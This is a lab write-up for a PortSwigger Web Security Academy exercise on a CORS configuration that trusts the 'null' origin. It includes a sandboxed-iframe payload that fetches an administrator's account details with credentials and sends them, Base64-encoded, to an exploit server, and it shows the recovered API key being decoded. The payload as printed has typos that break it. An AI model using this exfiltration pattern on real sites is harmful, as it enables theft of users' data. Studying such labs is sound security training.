---
title: "CORS Null Origin Trusted | PortSwigger"
description: >-
  CORS Null Origin Trusted notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: shuffle
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# CORS Null Origin Trusted

### CORS Vulnerability with Trusted Null Origin

{% embed URL="https://portswigger.net/web-security/CORS/lab-null-origin-whitelisted-attack" %}

Exploit a vulnerable CORS configuration that trusts the original `"null"`. The objective of the lab is to retrieve the API key from the administrator via a CORS query (with `credentials`) and upload the code to the exploit server. The lab is resolved when the administrator's API key is successfully submitted.

* The server returns `Access-Control-Allow-Credentials: true`.

<figure><img src="../../.gitbook/assets/{F14DF671-1D17-46A2-AB9F-F3A775778B8C}.png" alt=""><figcaption></figcaption></figure>

When the `Origin: jord4n.pro` header is sent, the domain is not reflected.

<figure><img src="../../.gitbook/assets/{CF9635A6-38F2-45F1-A377-3B6F8EF364F5}.png" alt=""><figcaption></figcaption></figure>

However, when sending `Origin: null`, the response accepts and reflects this value.

<figure><img src="../../.gitbook/assets/{089F3980-7237-4145-B15D-BE7AAE033760}.png" alt=""><figcaption></figcaption></figure>

Force a request from a page of `null` origin (e.g. via `iframe` using `srcdoc`) so that the CORS response considers the origin to be trustworthy and returns the data (with cookies using `withCredentials`).

```javascript
<iframe sandbox="allow-scripts" srcdoc="<<script>
    varrreq = new XMLHttpRequest();
    req.onload = function() {
    location = "https://exploit-0a3a00ab047b89dd8023021101ef0012.exploit-server.net/?apikey=" + btoa(req.responseText);
    );
    req.open("GET", "https://0a280071045626f880090316003b0053.web-security-academy.net/accountDetails", true);
    req.withCredentials = true;
    req.send();
</script>"></iframe>
```

<figure><img src="../../.gitbook/assets/{CD4C44D4-A7FB-476E-B5B0-8E288F1E9EBE}.png" alt=""><figcaption></figcaption></figure>

> Note: the principle is to execute this code from `null` origin (iframe `srcdoc`) so that the CORS response, which accepts `null`, returns sensitive data including cookies.

The recovered key, decoded from Base64:

```bash
echo "NkhBVGdaVWdUb0t2QU5PbXNzanRyY1pDRlpUQUVFYjk=" | base64 -d; echo
6HATgZUgToKvANOmssjtrcZCFZTAEEb9
```
